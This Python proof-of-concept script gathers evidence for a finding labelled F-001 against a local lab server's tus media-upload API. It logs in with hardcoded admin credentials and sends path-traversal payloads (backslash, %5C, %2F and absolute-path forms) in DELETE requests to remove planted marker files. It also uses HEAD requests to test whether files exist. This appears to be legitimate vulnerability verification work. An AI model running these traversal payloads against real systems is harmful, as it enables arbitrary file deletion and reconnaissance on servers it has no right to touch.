#!/usr/bin/env python3
"""F-001 supplementary evidence: auth requirement, encodings, HEAD oracle, absolute path."""
import http.cookiejar, os, re, sys, urllib.error, urllib.parse, urllib.request

BASE = os.environ.get("F001_BASE", "http://127.0.0.1:5099")
LAB = os.environ.get("F001_LAB", "C:" + chr(92) + "lab")
VICTIM = os.path.join(LAB, "victim.txt")
ABS = os.path.join("C:" + chr(92), "lab", "abs-victim.txt")
NL = chr(10)
BS = chr(92)

class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None

def opener(jar=None, redirect=False):
    hs = [urllib.request.HTTPCookieProcessor(jar)] if jar is not None else []
    if not redirect:
        hs.append(NoRedirect())
    return urllib.request.build_opener(*hs)

def login(jar):
    op = opener(jar, redirect=True)
    html = op.open(BASE + "/Login", timeout=60).read().decode("utf-8", "replace")
    m = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', html)
    data = urllib.parse.urlencode({
        "LoginForm.UserName": "admin",
        "LoginForm.Password": "Password1!",
        "LoginForm.RememberMe": "false",
        "__RequestVerificationToken": m.group(1),
    }).encode()
    try:
        r = opener(jar).open(urllib.request.Request(BASE + "/Login", data=data), timeout=60)
        return r.status in (301, 302) and "/Login" not in r.headers.get("Location", "")
    except urllib.error.HTTPError as e:
        return e.code in (301, 302) and "/Login" not in e.headers.get("Location", "")

def req(jar, method, fid):
    r = urllib.request.Request(BASE + "/api/media/tus/" + fid, method=method)
    r.add_header("Tus-Resumable", "1.0.0")
    try:
        return opener(jar).open(r, timeout=30).status
    except urllib.error.HTTPError as e:
        return e.code

def marker(path=None):
    p = path or VICTIM
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write("F-001 marker" + NL)

out = []
def log(s):
    print(s, flush=True)
    out.append(s)

log("== F-001 supplementary evidence ==")
log("base: " + BASE)
marker()
log("[unauth] DELETE traversal -> %s | victim exists: %s" % (req(None, "DELETE", ".." + BS + ".." + BS + ".." + BS + "victim.txt"), os.path.exists(VICTIM)))
jar = http.cookiejar.CookieJar()
log("[auth] login -> %s" % ("OK" if login(jar) else "FAILED"))
for name, payload in [
    ("raw backslash", ".." + BS + ".." + BS + ".." + BS + "victim.txt"),
    ("encoded %5C", "..%5C..%5C..%5Cvictim.txt"),
    ("encoded %2F", "..%2F..%2F..%2Fvictim.txt"),
]:
    marker()
    st = req(jar, "DELETE", payload)
    log("[auth] %-14s -> %s | deleted: %s" % (name, st, not os.path.exists(VICTIM)))
    marker()
marker()
log("[auth] HEAD oracle   -> %s (200 = file exists on disk)" % req(jar, "HEAD", ".." + BS + ".." + BS + ".." + BS + "victim.txt"))
try:
    os.remove(ABS)
except OSError:
    pass
marker(ABS)
log("[auth] absolute path -> %s | deleted: %s" % (req(jar, "DELETE", "C:" + BS + "lab" + BS + "abs-victim.txt"), not os.path.exists(ABS)))
marker()
log("[done] victim recreated at " + VICTIM)
os.makedirs(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "evidence"), exist_ok=True)
with open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "evidence", "advanced.txt"), "w", encoding="utf-8") as f:
    f.write(NL.join(out) + NL)